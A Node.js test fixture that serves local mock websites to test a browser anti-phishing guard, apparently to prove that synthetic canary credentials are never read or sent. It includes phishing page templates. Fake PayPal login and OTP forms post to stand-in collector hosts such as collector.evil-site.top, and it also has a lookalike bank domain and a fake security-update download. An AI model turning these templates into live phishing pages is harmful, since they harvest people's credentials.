'use strict';
// Local fixture websites for the Trust Layer guard. One server answers for many host names (the browser test maps each name to it),
// so the guard sees realistic addresses while nothing leaves the machine. Pages carry SYNTHETIC values in their fields on purpose:
// the tests prove those values are never read, sent or stored. Every request is logged by Host so a test can show what was fetched.
const http = require('node:http');
const https = require('node:https');

const CANARY_PW = 'SYNTHETIC_PW_CANARY_7f3a91';
const CANARY_OTP = 'SYNTHETIC_OTP_CANARY_482913';
const CANARY_CARD = 'SYNTHETIC_CARD_CANARY_4111';

const page = (title, body, head = '') => `<!doctype html><html><head><meta charset="utf-8"><title>${title}</title>${head}</head><body>${body}</body></html>`;
const loginForm = ({ action, method = 'POST', extra = '', pwId = 'pw' } = {}) => `<form ${action ? `action="${action}"` : ''} method="${method}"><label>Email <input name="email" type="email" value="synthetic@example.invalid"></label>
<label>Password <input id="${pwId}" name="password" type="password" autocomplete="current-password" value="${CANARY_PW}"></label>${extra}<button type="submit">Sign in</button></form>`;

const cardFrame = () => page('Card frame', `<form action="/confirm" method="POST"><label>Card number <input id="card" name="cardnumber" autocomplete="cc-number" value="${CANARY_CARD}"></label><button>Pay</button></form>`);
const loginFrame = action => page('Login frame', loginForm({ action }));
const framed = (title, src, attrs = '') => page(title, `<h1>${title}</h1><iframe ${attrs} src="${src}" width="420" height="260"></iframe>`);

const manyLinks = n => Array.from({ length: n }, (_, i) => `<li><a href="/item/${i}">Item number ${i}</a></li>`).join('') + '<li><a id="large-bad" href="https://secure-paypal-login.verify-account-update.top/">PayPal Account Verification</a></li>';

const ROUTES = {
  'acme-news.org': {
    '/': () => page('Acme News', `<h1>Acme News</h1>
<p><a id="l-about" href="/about">About us</a> · <a id="l-gh" href="https://github.com/acme/repo">View the repository</a> · <a id="l-wiki" href="https://www.wikipedia.org/wiki/Cat">Cat - Wikipedia</a> ·
<a id="l-google" href="https://accounts.google.com/">Sign in with Google</a> · <a id="l-paypal" href="https://www.paypal.com/checkout">Pay with PayPal</a> · <a id="l-file" href="https://cdn.acme-news.org/files/report.pdf">Download report.pdf</a></p>
<p><a id="bad-brand" href="https://secure-paypal-login.verify-account-update.top/">PayPal Account Verification</a> · <a id="bad-text" href="https://evil-collector.top/login">Log in at www.mybank.com now</a> ·
<a id="http-link" href="http://plain-shop.org/login">Plain shop</a></p><button id="add-link" type="button" onclick="var a=document.createElement('a');a.id='dynamic-bad';a.href='https://secure-paypal-login.verify-account-update.top/';a.textContent='PayPal Security Check';document.body.append(a)">Add a link</button>
<button id="spa-go" type="button" onclick="history.pushState({}, '', '/page2');document.getElementById('spa-area').innerHTML='<a id=&quot;spa-bad&quot; href=&quot;https://secure-paypal-login.verify-account-update.top/&quot;>PayPal Account Verification</a>'">Go to page 2</button><div id="spa-area"></div>`),
    '/large': () => page('Large page', `<ul>${manyLinks(600)}</ul>`),
    '/about': () => page('About', '<h1>About</h1>'),
    '/contact': () => page('Contact', '<h1>Contact</h1><form action="/send" method="POST"><label>Your name <input id="who" name="who"></label></form>'),
    '/downloads': () => page('Downloads', '<h1>Downloads</h1><p><a id="doc" href="/files/guide.pdf" download>Download the guide</a></p><p style="margin-top:60px"><a id="prog" href="/files/setup.exe">Get the app</a></p>')
  },
  'legit-store.com': {
    '/login': () => page('Legit Store - Sign in', `<h1>Sign in</h1>${loginForm({ action: '/session' })}`),
    '/checkout': () => page('Checkout', `<h1>Checkout</h1><form action="https://js.stripe.com/v3/confirm" method="POST"><label>Card number <input id="card" name="cardnumber" autocomplete="cc-number" value="${CANARY_CARD}"></label><label>CVC <input name="cvc" autocomplete="cc-csc" value="123"></label><button>Pay</button></form>`)
  },
  'northwind.org': { '/login': () => page('SSO App', `<h1>Welcome</h1>${loginForm({ action: 'https://accounts.google.com/o/oauth2/auth', method: 'GET' })}`) },
  'forms-vendor.org': { '/login': () => page('Vendor portal', `<h1>Portal login</h1>${loginForm({ action: 'https://forms.unknown-vendor.org/submit' })}`) },
  'plain-shop.org': { '/login': () => page('Plain Shop - Log in', `<h1>Log in</h1>${loginForm({ action: '/session' })}`) },
  'secure-paypal-login.verify-account-update.top': {
    '/signin': () => page('PayPal - Log in to your account', `<img class="logo" alt="PayPal logo" width="40" height="40" src="data:image/gif;base64,R0lGODlhAQABAAAAACw="><h1>Log in to PayPal</h1>${loginForm({ action: 'https://collector.evil-site.top/p.php' })}`),
    '/verify': () => page('PayPal - Verify it is you', `<h1>PayPal verification</h1><form action="https://collector.evil-site.top/otp.php" method="POST"><label>Verification code <input id="otp" name="otp" autocomplete="one-time-code" value="${CANARY_OTP}"></label><button>Verify</button></form>`),
    '/': () => page('Landing', '<h1>Welcome</h1>'),
    '/note': () => page('Note', '<h1>Update</h1><form action="/send" method="POST"><label>Full name <input id="who" name="fullname"></label></form>'),
    '/get': () => page('Update', '<h1>Security update</h1><p style="margin-top:300px"><a id="prog" href="/files/security-update.exe">Download security update</a></p>'),
    '/embed': () => page('PayPal - Log in to your account', '<h1>Log in to PayPal</h1><iframe src="https://collector.evil-site.top/cred-frame" width="420" height="260"></iframe>')
  },
  'www.mybank.com': {
    '/login': (q) => page('MyBank - Sign in', `<h1>MyBank online</h1>${q.v === '2' ? loginForm({ action: 'https://evil-collector.top/p' }) : q.v === '3' ? loginForm({ action: '/session', extra: '<label>Mother maiden name <input name="maiden"></label>' }) : loginForm({ action: '/session' })}`)
  },
  'rnybank.com': { '/login': () => page('MyBank - Sign in', `<h1>MyBank online</h1>${loginForm({ action: '/session' })}`) },
  // Frame scenarios: the field lives in an embedded frame, never in the page itself.
  'blueharbor.org': {
    '/same': () => framed('Account', '/login-frame'),
    '/login-frame': () => loginFrame('/session'),
    '/pay': () => framed('Checkout', 'https://js.stripe.com/pay-frame'),
    '/pay-unknown': () => framed('Checkout', 'https://paywidgets.org/frame'),
    '/embed-evil': () => framed('Member area', 'https://collector.evil-site.top/cred-frame'),
    '/nested': () => framed('Checkout', '/mid'),
    '/mid': () => framed('Inner', 'https://js.stripe.com/pay-frame'),
    '/nested-unknown': () => framed('Checkout', '/mid2'),
    '/mid2': () => framed('Inner', 'https://paywidgets.org/frame'),
    '/missing': () => page('Mixed frames', `<h1>Mixed frames</h1><iframe sandbox src="/login-frame" width="300" height="200"></iframe><iframe srcdoc="&lt;form&gt;&lt;input type=password name=pw&gt;&lt;/form&gt;" width="300" height="120"></iframe><iframe src="/does-not-exist" width="200" height="80"></iframe>${loginForm({ action: '/session' })}`),
    '/wide': () => page('Many frames', Array.from({ length: 30 }, (_, i) => `<iframe src="https://embedhost.org/slot?i=${i}" width="120" height="60"></iframe>`).join(''))
  },
  'js.stripe.com': { '/pay-frame': () => cardFrame() },
  'paywidgets.org': { '/frame': () => cardFrame() },
  'embedhost.org': { '/slot': () => page('Slot', '<p>advertisement</p>') },
  'collector.evil-site.top': { '/cred-frame': () => loginFrame('/p.php') },
  // The URL model itself rates this name CAUTION: it stands in for "a caution result" in the badge test.
  'frames-host.org': { '/': () => page('Frames host', '<h1>Frames host</h1>') },
  'wiki-like.org': { '/login': () => page('Wiki-like', `<h1>Sign in</h1>${loginForm({ action: '/session' })}`) }
};

function createGuardSites({ httpPort = 8080, httpsPort = 8443, tls = null } = {}) {
  const hits = [];
  const handler = (req, res) => {
    const host = String(req.headers.host || '').toLowerCase().replace(/:\d+$/, '');
    const url = new URL(req.url, 'http://x');
    hits.push(`${req.method} ${host}${url.pathname}`);
    if (req.method !== 'GET') { res.writeHead(405); return res.end(); }
    const route = ROUTES[host]?.[url.pathname];
    if (!route) { res.writeHead(404, { 'content-type': 'text/plain' }); return res.end('not found'); }
    res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' });
    res.end(route(Object.fromEntries(url.searchParams)));
  };
  const servers = [];
  const start = () => Promise.all([
    new Promise(r => { const s = http.createServer(handler).listen(httpPort, '127.0.0.1', r); servers.push(s); }),
    ...(tls ? [new Promise(r => { const s = https.createServer(tls, handler).listen(httpsPort, '127.0.0.1', r); servers.push(s); })] : [])
  ]);
  return { hits, start, stop: () => Promise.all(servers.map(s => new Promise(r => s.close(r)))) };
}

module.exports = { createGuardSites, CANARY_PW, CANARY_OTP, CANARY_CARD, ROUTES };
